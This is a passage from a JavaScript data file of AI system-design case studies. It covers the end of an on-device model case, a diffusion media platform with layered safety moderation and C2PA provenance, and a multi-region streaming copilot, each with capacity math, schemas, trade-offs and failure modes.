            "Cross-Device Sync: Messages and memory summaries encrypt end-to-end (E2EE) on device and sync via append-only CRDT/Lamport-clock delta log when connectivity returns."
        ],
        lld: {
            entities:
                `local_models (model_id TEXT PK, quant TEXT, file_size_bytes BIGINT, sha256 TEXT, min_ram_gb INT, local_path TEXT, status ENUM)
local_threads (thread_id UUID PK, lamport_ts BIGINT, encrypted_blob BLOB, execution_origin ENUM('LOCAL','CLOUD'), sync_state ENUM)
device_telemetry (thermal_state ENUM('NOMINAL','FAIR','SERIOUS','CRITICAL'), battery_pct INT, free_ram_mb INT, active_kv_mb INT)`,
            stateMachine:
                "Model Manager: `NOT_INSTALLED -> DOWNLOADING_WIFI -> VERIFYING_SHA256 -> READY_MMAP -> LOADED_IN_RAM -> EVICTED_IDLE`. Request Router: `EVALUATING_DEVICE -> (LOCAL_RUN | CLOUD_ESCALATE | OFFLINE_QUEUE)`.",
            concurrency:
                "Strict single-active-local-inference mutex on device (running 2 local LLMs concurrently triggers instant OS OOM kill); unload weights from GPU/RAM after 3 minutes of idle time so background OS apps stay responsive.",
            apiAndToolContracts:
                `Local vs. Cloud Routing Policy (Executed On-Device in < 5ms):
function selectExecutionTarget(prompt, device) {
  if (prompt.isPrivateVault || !device.isOnline) return "LOCAL_SLM";
  if (device.thermalState === "SERIOUS" || device.batteryPct < 15) return "CLOUD_FAST";
  if (prompt.tokens > 4096 || prompt.complexityScore > 0.72) return "CLOUD_FRONTIER";
  return "LOCAL_SLM";
}`
        },
        tradeOffs: [
            {
                decision: "MoE vs. Dense Quantized Local Models",
                chosen: "Sparse Mixture-of-Experts (MoE) or compact 3B–8B Q4_K_M",
                rejected: "Large dense 30B+ models saturating laptop/phone memory bandwidth",
                rationale: "MoE reads only a small fraction of weights per token, delivering 3×–5× higher tokens/sec with dramatically lower thermal heat and fan noise."
            },
            {
                decision: "Weight Loading Strategy",
                chosen: "Memory-mapped (`mmap`) files + idle auto-eviction",
                rejected: "Keeping full weights pinned permanently in heap RAM",
                rationale: "Allows instant cold-start loading via OS page cache and avoids iOS/Android jetsam termination when user switches apps."
            }
        ],
        technicalTerms: [
            { term: "SLM (Small Language Model)", plain: "Compact 1B–8B model engineered to run fast inside mobile or laptop memory envelopes." },
            { term: "Q4_K_M Quantization", plain: "Mixed 4-bit quantization format balancing compact disk/RAM size with high preserved accuracy." },
            { term: "mmap (Memory-Mapped I/O)", plain: "Mapping model weight files directly into virtual memory for fast startup without double-copying RAM." }
        ],
        failureModes: [
            {
                failure: "Sustained local generation overheats device & drains battery",
                impact: "OS throttles CPU/GPU frequency by 60%, dropping speed to 4 tok/s and alarming the user.",
                recovery: "Subscribe to OS thermal notifications (`ProcessInfo.thermalState`); automatically shed to cloud (when online) or enforce cooldown cap and show non-intrusive status."
            },
            {
                failure: "Corrupted or partial 4 GB model download over flaky mobile data",
                impact: "App crashes inside native inference engine on first prompt.",
                recovery: "Download to `.tmp` with HTTP Range resume, verify full SHA-256 checksum + Ed25519 signature before atomic rename, and keep previous working version until smoke-tested."
            },
            {
                failure: "Local SLM hallucinates on knowledge-heavy question while offline",
                impact: "Small 3B model invents plausible-sounding wrong facts.",
                recovery: "Train/prompt local SLM for strict abstention on open-world trivia, ground strictly in local SQLite-vec docs, and offer a 1-tap 'Ask Cloud when back online' queue button."
            }
        ]
    },

    /* ========================================================================
       CASE 16: Generative Media Platform (Text-to-Image & Video Diffusion)
    ======================================================================== */
    {
        id: "case-16-diffusion-media",
        number: "CASE 16",
        title: "Generative Media Platform (Text-to-Image & Video Diffusion)",
        tags: ["Inference", "Infra & Cost", "Safety & Evals"],
        tagline:
            "Scalable async diffusion serving cluster running DiT/FLUX image & short-video pipelines with prompt safety gates, warm GPU weight/ControlNet caching, step-progress streaming, and C2PA provenance watermarking.",
        keyMetrics: [
            { label: "Image SLA", value: "3.5–7s (20–28 Steps)" },
            { label: "Video Clip", value: "18–45s Async Queue" },
            { label: "Weight Cache", value: "Warm HBM + NVMe Pool" },
            { label: "Provenance", value: "C2PA + NSFW Gate" }
        ],
        functionalReqs: [
            "Generate high-resolution images (1024×1024) and 4–8s short video clips from text prompts, style LoRAs, and ControlNet/reference poses.",
            "Stream live generation step progress (`25% -> 50% -> low-res preview -> final PNG/MP4`) and support instant Cancel.",
            "Enforce strict input prompt safety + post-generation pixel NSFW/CSAM classifiers before returning media URLs.",
            "Embed cryptographic C2PA Content Credentials + invisible perceptual watermarks on every generated asset."
        ],
        nonFunctionalReqs: [
            "Image p95 completion < 7s (excluding safety blocks); interactive users (P0) must never starve behind bulk campaign batches (P2).",
            "GPU cold-start swap overhead < 1.5s when switching base models or ControlNet/LoRA adapters.",
            "Zero unmoderated NSFW/copyright-policy bypasses stored in public CDN buckets."
        ],
        capacityMath:
            `1. Diffusion Compute Math (200,000 image renders/day, peak 6× = ~14 renders/sec):
   - Modern 12B DiT (Diffusion Transformer, BF16/FP8) takes ~150ms per denoising step at 1024×1024 on 1× H100.
   - 24 steps × 150ms + 250ms T5/CLIP text encode + 200ms VAE decode ≈ 4.05 seconds/image on 1× H100!
   - At 14 peak images/sec × 4.05s = ~57 concurrent active GPU slots (Little's Law!) -> ~64× H100s (+N+1 HA).
2. Weight & Adapter VRAM Budget (80 GB H100):
   - DiT Base (FP8 ~12 GB) + Text Encoders (T5-XXL FP8 ~5 GB) + VAE (~0.5 GB) = ~17.5 GB base.
   - Pin 8 popular style LoRAs (~250 MB each) + 2 ControlNets (~2.5 GB) = ~7 GB -> plenty of VRAM for batched CFG/activations!
3. CDN & Object Storage:
   - 200k PNG/WebP images/day × 1.2 MB ≈ 240 GB/day (~7.2 TB/mo in S3 + CloudFront signed URLs).`,
        hldFlow: [
            "Client submits `POST /v1/media/generate` -> API Edge checks tenant credits/TPM-equivalent compute units and runs Input Prompt Safety Classifier (<20ms) + optional LLM Prompt Enhancer.",
            "Gateway enqueues `media_job` onto priority Kafka/Redis queue keyed by `model_family` (consistent hashing keeps `flux-pro` jobs landing on GPUs already holding `flux-pro` in HBM!).",
            "Diffusion Worker pulls job, skips cold disk load via warm HBM/Host-RAM weight cache, encodes prompt via CLIP/T5, and runs 20–28 iterative UNet/DiT denoising steps (publishing step % + optional TAESD tiny preview frames to Redis Stream -> SSE).",
            "VAE Decoder converts latent tensor to 1024×1024 pixels; Post-Gen Safety Classifier (CLIP-NSFW + skin/pose detector) inspects pixels *before* upload—never publishing blocked outputs.",
            "Provenance Signer embeds C2PA cryptographic manifest + invisible watermark, uploads asset to private S3, and emits signed CDN URL on the SSE `done` event."
        ],
        lld: {
            entities:
                `media_jobs (job_id UUID PK, tenant_id UUID, model_id TEXT, lora_ids TEXT[], steps INT, seed BIGINT, status ENUM, progress_pct INT, s3_key TEXT, c2pa_hash TEXT)
worker_weight_cache (worker_id TEXT, pinned_base_model TEXT, warm_loras TEXT[], free_vram_mb INT)`,
            stateMachine:
                "QUEUED -> PROMPT_SAFE -> DENOISING_STEPS -> VAE_DECODING -> PIXEL_SAFETY_CHECK -> SIGNING_C2PA -> COMPLETED | BLOCKED_SAFETY | CANCELLED.",
            concurrency:
                "Worker checks Redis cancel flag (`cancel:job:{id}`) between every denoising step so canceled jobs abort within 150ms instead of wasting remaining GPU seconds.",
            apiAndToolContracts:
                `POST /v1/media/generate
Body: { "prompt": "Isometric server architecture icon, clean blueprint", "model": "dit-12b-fp8", "steps": 24, "seed": 42, "lora": "blueprint-v2" }
SSE Progress Events:
  event: progress | data: {"step": 12, "total": 24, "pct": 50}
  event: done     | data: {"url": "https://cdn.example.com/signed/...", "c2pa_verified": true}`
        },
        tradeOffs: [
            {
                decision: "Job Execution Model",
                chosen: "Async Queue + Consistent-Hash Model Affinity + SSE Progress",
                rejected: "Synchronous HTTP POST blocking API threads for 5–40s",
                rationale: "Long-running renders survive mobile disconnects, avoid ALB timeouts, and let workers cancel aborted steps between iterations."
            },
            {
                decision: "Distilled Few-Step vs. Full 28-Step Diffusion",
                chosen: "Tiered: 4–8 step distilled preview/draft -> 24–28 step final",
                rejected: "Running 50-step heavy video/image pipelines on every exploratory draft",
                rationale: "4-step consistency/rectified-flow models render drafts in <1s (6× cheaper) while reserving 28-step passes for final exports."
            }
        ],
        technicalTerms: [
            { term: "Diffusion / DiT", plain: "Iterative denoising neural network that transforms random Gaussian noise into crisp images/video over 4–30 steps." },
            { term: "C2PA Watermarking", plain: "Cryptographic provenance standard embedding tamper-evident 'AI-generated' metadata inside media files." },
            { term: "Consistent Hashing", plain: "Routing requests for the same base model/LoRA to GPUs that already hold those 12 GB+ weights warm in VRAM." }
        ],
        failureModes: [
            {
                failure: "Cold model thrashing when 5 different 12 GB base models alternate on the same GPU",
                impact: "Each model swap loads 12–20 GB from NVMe/S3, adding 8–20 seconds of dead GPU wait per image.",
                recovery: "Maintain dedicated model-affinity worker pools via Consistent Hashing and keep secondary models pinned in 512 GB Host DDR5 RAM (~0.5s PCIe swap)."
            },
            {
                failure: "Prompt passes text filter via euphemisms, yet generates unsafe pixels",
                impact: "Violating image gets cached on public CDN.",
                recovery: "Always run dual-stage moderation: fast text filter pre-queue AND pixel NSFW classifier after VAE decode *before* S3/CDN upload."
            },
            {
                failure: "User clicks Regenerate 4 times rapidly on a slow video render",
                impact: "4× wasted GPU minutes running obsolete jobs.",
                recovery: "Set `cancel:job:{prev_id}` in Redis on new submit; worker polls flag between every denoising step and aborts within <200ms."
            }
        ]
    },

    /* ========================================================================
       CASE 17: Global Real-Time Multi-Region Streaming AI Copilot (50k RPS)
    ======================================================================== */
    {
        id: "case-17-global-realtime-copilot",
        number: "CASE 17",
        title: "Global Real-Time Multi-Region Streaming AI Copilot (50k RPS)",
        tags: ["Infra & Cost", "LLD", "Inference"],
        tagline:
            "Mission-critical 50k RPS active-active global AI platform combining Geo-Residency routing, Bulkheads, AIMD concurrency, bounded Hedging, sub-second Flink Streaming RAG, Saga compensating workflows, DLQs, and KEDA/MIG GPU fleets.",
        keyMetrics: [
            { label: "Global Scale", value: "50k Peak RPS (3 Regions)" },
            { label: "Stream RAG Lag", value: "< 800 ms Flink -> HNSW" },
            { label: "p99 TTFT SLA", value: "< 650 ms w/ AIMD + Hedge" },
            { label: "Security", value: "mTLS + Tenant BYOK KMS" }
        ],
        functionalReqs: [
            "Serve real-time copilot assistance (live SOC cybersecurity triage, trading-desk news synthesis, or live call-center guidance) globally across US, EU, and APAC with strict GDPR/sovereign regional pinning.",
            "Ingest live streaming events (alerts, market feeds, transcripts) into searchable vector memory within < 1 second.",
            "Execute multi-service enterprise actions (ERP hold + Ledger credit + Ticket update) with automatic Saga rollback if any downstream step fails.",
            "Support Enterprise Dedicated Bulkheads with tenant-owned BYOK KMS encryption and instant cryptographic erasure."
        ],
        nonFunctionalReqs: [
            "99.99% multi-region availability; automatic regional failover < 15s without thundering-herd prefill collapse.",
            "p99 TTFT < 650ms even during noisy-neighbor surges or single-shard slowdowns (Bulkheads + AIMD + <=5% bounded Hedging).",
            "Zero blocked Kafka ingestion partitions from poison-pill payloads (DLQ quarantine after 3 retries).",
            "Zero dropped SSE streams during Kubernetes GPU/gateway rolling upgrades (`PodDisruptionBudget` + 30s drain)."
        ],
        capacityMath:
            `1. Global Active-Active Traffic & Bulkheads (50,000 Peak RPS across 3 Regions):
   - US = 24,000 RPS | EU (GDPR-pinned) = 16,000 RPS | APAC = 10,000 RPS.
   - 20% traffic = Enterprise Dedicated Bulkheads (isolated gateway pools + dedicated GPU slices); 80% = Shared Multi-Tenant Pool with AIMD + P0/P2 shedding.
   - Regional Failover Headroom: Each region keeps 30% warm KV-prefix standby + instant P2 shedding so non-pinned regional spillover absorbs cleanly.
2. Sub-Second Streaming RAG (12,000 live events/sec -> Kafka -> Flink -> Hot/Cold Vector):
   - Flink windowed chunking + micro-batched embedding on MIG GPU slices = ~380ms -> Hot In-Memory HNSW (24h rolling, ~18 GB RAM) + async Cold DiskANN archive (200M historical events).
3. GPU Fleet Autoscaling & Hedging Overhead:
   - KEDA scales GPU pods when KV_Cache_Util > 72% or Prefill_Queue > 40ms using pre-warmed NVMe/Lustre tensor streaming (~25s warm scale vs 8 min cold pull!).
   - Bounded Hedging on P0 search/fast-tier reads at p95 timer adds <= 0.75% compute overhead while cutting p99 tail latency by ~40%.`,
        hldFlow: [
            "Global Edge (Anycast + Geo-DNS) enforces compliance residency (`EU` -> `eu-central` only) and routes active-active traffic across regional cells over zero-trust SPIFFE/mTLS.",
            "Regional Gateway isolates Enterprise Dedicated vs. Shared Multi-Tenant traffic via separate Bulkhead thread/connection pools, validates BYOK tenant KMS keys, and enforces AIMD adaptive concurrency.",
            "Real-Time Streaming RAG Pipeline: Live Kafka events flow through Apache Flink (windowed chunking + MIG GPU micro-batch embeddings) into an in-memory Hot HNSW tier in <800ms, while poison-pill payloads quarantine to a DLQ after 3 retries and Cold compaction merges into DiskANN.",
            "Orchestrator fans out queries across Hot+Cold RAG with bounded Hedged Requests (firing a backup shard read if p95 > 90ms, auto-disabled if cluster KV > 75%).",
            "KEDA-managed vLLM / Multi-LoRA GPU pods (pre-staged on NVMe/Lustre caches, drained gracefully via 30s PDBs) stream tokens into Redis Streams -> SSE.",
            "For multi-service tool mutations, the Durable Saga Coordinator executes forward steps with Idempotency Keys; if Step N fails permanently, compensating undo actions roll back Steps N-1..1 automatically."
        ],
        lld: {
            entities:
                `tenant_residency (tenant_id UUID PK, home_region TEXT, residency_locked BOOL, bulkhead_tier ENUM('DEDICATED','SHARED'), kms_byok_arn TEXT)
saga_executions (saga_id UUID PK, run_id UUID, status ENUM('RUNNING','COMPENSATING','COMPENSATED','COMPLETED'), completed_steps JSONB)
dlq_quarantine (dlq_id UUID PK, topic TEXT, partition_key TEXT, payload_s3_ref TEXT, error_reason TEXT, retry_count INT)`,
            stateMachine:
                "Saga Workflow: `STEP_1_DONE -> STEP_2_DONE -> STEP_3_FAILED -> COMPENSATING_STEP_2 -> COMPENSATING_STEP_1 -> COMPENSATED`. Streaming Event: `KAFKA_INGEST -> FLINK_EMBED -> HOT_HNSW | DLQ_QUARANTINED`.",
            concurrency:
                "Bulkhead semaphore per `(tenant_tier, downstream_service)` + AIMD additive-increase/multiplicative-decrease limiters + dedicated Kafka backfill topics so historical re-indexing never stalls sub-second Hot HNSW lag.",
            apiAndToolContracts:
                `Saga Step & Compensator Contract:
{
  "step": "reserve_erp_inventory",
  "forward": { "tool": "erp.reserve", "idempotency_key": "saga_88:s1:fwd" },
  "compensate": { "tool": "erp.release", "idempotency_key": "saga_88:s1:undo" }
}
// AIMD Concurrency Guard: if (p99_ttft > 650 || kv_util > 0.78) limit = Math.floor(limit * 0.8); else limit += 1;`
        },
        tradeOffs: [
            {
                decision: "Multi-Region Data Residency vs. Global Load Balancing",
                chosen: "Strict Home-Region Pinning for GDPR/BYOK Tenants + Active-Active Cells within Compliant Zones",
                rejected: "Routing EU prompts blindly to US GPUs whenever US has spare capacity",
                rationale: "Violating GDPR residency voids enterprise contracts; regional cells with 30% warm standby + P2 shedding give both compliance and resilience."
            },
            {
                decision: "Tail Latency Mitigation",
                chosen: "Bulkheads + AIMD Concurrency + <=5% Bounded Hedging (auto-off >75% KV)",
                rejected: "Unbounded retries or 100% hedged duplicate calls",
                rationale: "Retries and unbounded hedging amplify saturation into full cluster meltdowns; AIMD + bounded hedging cut p99 safely."
            }
        ],
        technicalTerms: [
            { term: "Bulkhead Isolation", plain: "Dedicated thread, queue, and GPU partitions preventing one noisy tenant from sinking the platform." },
            { term: "Saga Pattern", plain: "Durable reverse-order compensating actions rolling back multi-service agent workflows on partial failure." },
            { term: "AIMD Adaptive Concurrency", plain: "Feedback-loop concurrency cap that throttles automatically when p99 TTFT rises." }
        ],
        failureModes: [
            {
                failure: "Regional `us-east` outage shifts 24k RPS onto `us-west` with cold KV caches",
                impact: "Sudden uncached prefill surge triggers 10s TTFT and OOM preemptions.",
                recovery: "30% warm standby + instant P2 batch load shedding + AIMD concurrency clamp absorb P0 interactive streams cleanly under 15s."
            },
            {
                failure: "Corrupted 500 MB malformed binary event hits Kafka Streaming RAG topic",
                impact: "Flink/Embedding consumer crashes repeatedly, stalling sub-second freshness for everyone.",
                recovery: "Enforce strict max payload guard + 3 jittered retries -> route poison pill to `dlq_quarantine` and page alerting while partition keeps moving."
            },
            {
                failure: "Multi-step Saga crashes mid-compensation during pod rollout",
                impact: "ERP inventory stays locked even though store credit was voided.",
                recovery: "Durable Postgres Saga log resumes `COMPENSATING` state on new worker, re-running idempotent `erp.release` safely."
            }
        ]
    }
];